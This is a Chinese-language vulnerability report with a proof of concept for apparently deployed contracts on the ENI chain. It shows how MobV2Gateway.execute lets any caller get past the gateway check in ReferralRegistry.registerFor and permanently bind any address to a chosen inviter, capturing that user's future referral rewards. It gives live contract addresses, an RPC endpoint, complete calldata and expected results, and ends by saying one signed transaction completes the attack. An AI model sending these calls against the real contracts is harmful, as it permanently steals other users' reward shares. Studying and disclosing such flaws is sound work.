# ENI 链 MobV2Gateway.execute → ReferralRegistry.registerFor 守卫穿透

## 0. 结论

`MobV2Gateway.execute(address target, bytes data)` 是一个"受信转发器"：
- 只允许 target ∈ allowedTarget 白名单；
- 转发前在 `data` 尾部追加 `bytes20(msg.sender)`。

`ReferralRegistry.registerFor(address user, address inviter)` 的鉴权写的是
**plain `msg.sender != gateway`**，不是 EIP-2771 风格的 `_msgSender()`：

```solidity
// ReferralRegistry.sol (参考行号 98-103)
function registerFor(address user, address inviter) external {
    if (msg.sender != gateway) revert NotGateway();   // 0xe7e601db
    if (inviter == address(0)) revert ZeroAddress();
    _register(user, inviter, false);
}
```

因此：
- 普通 EOA 直连 `registerFor` → 恒 revert `NotGateway()`；
- 任意 EOA 把同一 calldata 塞进 `execute` → `msg.sender == gateway` 成立，守卫被穿透，
  `user` / `inviter` 完全由调用者数据决定。

后果：任意地址（含真实新用户、大户）可在其自行注册前被永久绑定到指定邀请人门下；
`_register` 无解绑/注销函数 ⇒ 绑定永久；inviter 取 `rootCode` 时资格检查（workingCardCount /
maxActiveUntil）整体跳过。推荐关系直接决定 RewardDistributor 的 Direct 10% 与 Level/Team 分成，
并是 MiningSystem.activate 的前置条件。

---

## 1. 目标常量（ENI 链 chainId 263 = 0x107）

| 名称 | 地址 / 值 |
|---|---|
| RPC（实例） | `POST https://scan.eni.top/api/eth-rpc`（JSON-RPC，eth_call 只读） |
| MobV2Gateway（受信转发器） | `0x4b70e17c5bd9ba82cdc336cf34a9b0b4aab73f0c` |
| ReferralRegistry | `0xd65b04a11916fa2aa8cde4efcd27cbf96cdf4192` |
| rootCode（跳过邀请人资格检查） | `0x2a76877d279a4bf995a8b2505ce2faaf4aeeffc1` |
| 链上现值 | `gateway()`=0x4b70…3f0c；`rootCode()`=0x2a76…ffc1；`registeredUserCount`=0x1771(6001)；`referralDepth`=0x32(50) |

函数选择器：
- `execute(address,bytes)` = `0x1cff79cd`
- `registerFor(address,address)` = `0xc509c12b`
- `isRegistered(address)` / `inviterOf(address)` 按 ABI 现算，别写死
- 错误码：`NotGateway()`=0xe7e601db，`TargetNotAllowed(address)`=0xe356c1d3，
  `ForwardedCallFailed(bytes)`=0xcb24546e，`InviterNotRegistered(address)`=0xa51a7ce6，
  `UserAlreadyRegistered(address)`=0x9e676ee7，`UnauthorizedBusiness()`=0xe3bb565a

## 2. 复现四步（全部 eth_call，无需签名）

以下 `from` 可用任意 EOA（示例 `0x3333…3333`）。

### 步骤 1 — 阴性基线：直连 registerFor 被挡

```http
POST /api/eth-rpc
{"jsonrpc":"2.0","id":1,"method":"eth_call","params":[{
  "from":"0x3333333333333333333333333333333333333333",
  "to":"0xd65b04a11916fa2aa8cde4efcd27cbf96cdf4192",
  "data":"0xc509c12b\
0000000000000000000000002222222222222222222222222222222222222222\
0000000000000000000000002a76877d279a4bf995a8b2505ce2faaf4aeeffc1"
},"latest"]}
```

期望：

```json
{"error":{"code":3,"data":"0xe7e601db","message":"execution reverted"}}
```

`0xe7e601db` = `NotGateway()`。这一步证明该入口对普通调用者是关闭的。

### 步骤 2 — 阳性：同一 calldata 经网关 execute 转发

`execute` 的 data = `0x1cff79cd` + abi.encode(address target, bytes payload)。
payload 就是步骤 1 那 0x64 字节的 `registerFor` calldata（不加尾部地址，网关自己追加）。

```http
POST /api/eth-rpc
{"jsonrpc":"2.0","id":1,"method":"eth_call","params":[{
  "from":"0x3333333333333333333333333333333333333333",
  "to":"0x4b70e17c5bd9ba82cdc336cf34a9b0b4aab73f0c",
  "data":"0x1cff79cd\
000000000000000000000000d65b04a11916fa2aa8cde4efcd27cbf96cdf4192\
0000000000000000000000000000000000000000000000000000000000000040\
0000000000000000000000000000000000000000000000000000000000000064\
c509c12b\
0000000000000000000000002222222222222222222222222222222222222222\
0000000000000000000000002a76877d279a4bf995a8b2505ce2faaf4aeeffc1"
},"latest"]}
```

期望：

```json
{"result":"0x00000000000000000000000000000000000000000000000000000000000000200000000000000000000000000000000000000000000000000000000000000000"}
```

即返回空 bytes ⇒ `registerFor` 正常执行完毕，`user=0x2222…`、`inviter=rootCode` 由调用者指定。

### 步骤 3 — 白名单对照：网关并非无条件转发

```json
{"jsonrpc":"2.0","id":1,"method":"eth_call","params":[{
  "from":"0x3333333333333333333333333333333333333333",
  "to":"0x4b70e17c5bd9ba82cdc336cf34a9b0b4aab73f0c",
  "data":"0x1cff79cd\
0000000000000000000000002222222222222222222222222222222222222222\
0000000000000000000000000000000000000000000000000000000000000040\
0000000000000000000000000000000000000000000000000000000000000004\
4420e486"
},"latest"]}
```

期望：`error.data` 以 `0xe356c1d3` 开头并附地址 → `TargetNotAllowed(address)`。
这一步排除"网关什么都转发"的误判。

### 步骤 4 — 邀请人资格对照（rootCode 分支）

- `inviter = 0x3333…`（验证者自身，未注册）→ 网关包 `ForwardedCallFailed(0xcb24546e)`，
  内层 `0xa51a7ce6` + 地址 → `InviterNotRegistered`；
- `inviter = 0x2a76877d279a4bf995a8b2505ce2faaf4aeeffc1`（rootCode）→ 同一调用成功。

⇒ rootCode 分支完全跳过 `workingCardCount(inviter)>0 && maxActiveUntil(inviter)>now`。

## 3. `_register` 校验顺序与不可逆性

`_register(user, inviter, imported)` 顺序：
1. `user != address(0)`
2. `!isRegistered[user]`（否则 `UserAlreadyRegistered` 0x9e676ee7）
3. `user != inviter`
4. `inviter` 已注册
5. 非 imported 且 `inviter != rootCode` 时：`miningSystem.workingCardCount(inviter) > 0 && maxActiveUntil(inviter) > now`
6. 写 `isRegistered / inviterOf / _directReferrals / registeredUserCount`

合约无任何注销/解绑函数 ⇒ binding 永久。

## 4. 影响面

- `RewardDistributor_impl.sol:215-300` 的 `recordMiningActivation / recordDirectReward /
  recordWithdrawalRewards / recordMintFeeTeamRewards` 全部沿 `referrals.inviterOf(account)`
  逐层发放（Direct 10% 及 Level/Team 档）。
- `MiningSystem_impl.sol:405` 的 `activate` 要求 `inviterOf(account) != address(0)`。
- 因此任何人可在真实用户注册前抢跑绑定，永久截流其后续分成；也可向
  `registeredUserCount`（现 6001）与邀请人直属列表灌入任意条目。

## 5. 边界：为什么资金面没被打穿

金库侧 `paySaleUsdt` 同样用尾部 20 字节做 `_msgSender`，但：
- 网关转发时尾部恒为**外层调用者自身地址**（`bytes20(msg.sender)` 由网关追加，攻击者不可改）；
- 网关自身不在金库 `businessAuthorized` 白名单。

实测：`paySaleUsdt`（0xaf3e8df2）① from=0x3333…+尾部=白名单 TradingRouter → `0xe3bb565a UnauthorizedBusiness()`
（按外层 from 判定）；② from=网关+尾部=白名单 → 成功；③ from=网关+尾部=0x3333… → 仍 `UnauthorizedBusiness`。

⇒ 同一机制在资金侧不可伪造，劫持面仅限推荐关系，未形成金库净流出。

## 6. 失败排查

| 现象 | 原因 |
|---|---|
| 直连也成功 | 守卫已改版（换成 `_msgSender()` 或去掉校验），本条失效 |
| execute 报 `TargetNotAllowed` | target 不在 allowedTarget，先读白名单 |
| `ForwardedCallFailed` 内层 `InviterNotRegistered` | inviter 未注册且非 rootCode |
| `UserAlreadyRegistered` | 目标地址已被绑定（不可逆，换地址） |
| 返回成功但读不到 inviterOf | 读的是不同链/不同合约地址，核对 chainId 263 与 0xd65b…4192 |

## 7. 只读结论 vs 落地

本条全部为 `eth_call(latest)` 模拟，未签名、未广播任何交易。真实落地需由攻击者 EOA 发一笔
`MobV2Gateway.execute(ReferralRegistry, registerForCalldata)` 交易并付 gas；钱包/RPC 侧是否额外拦截未测。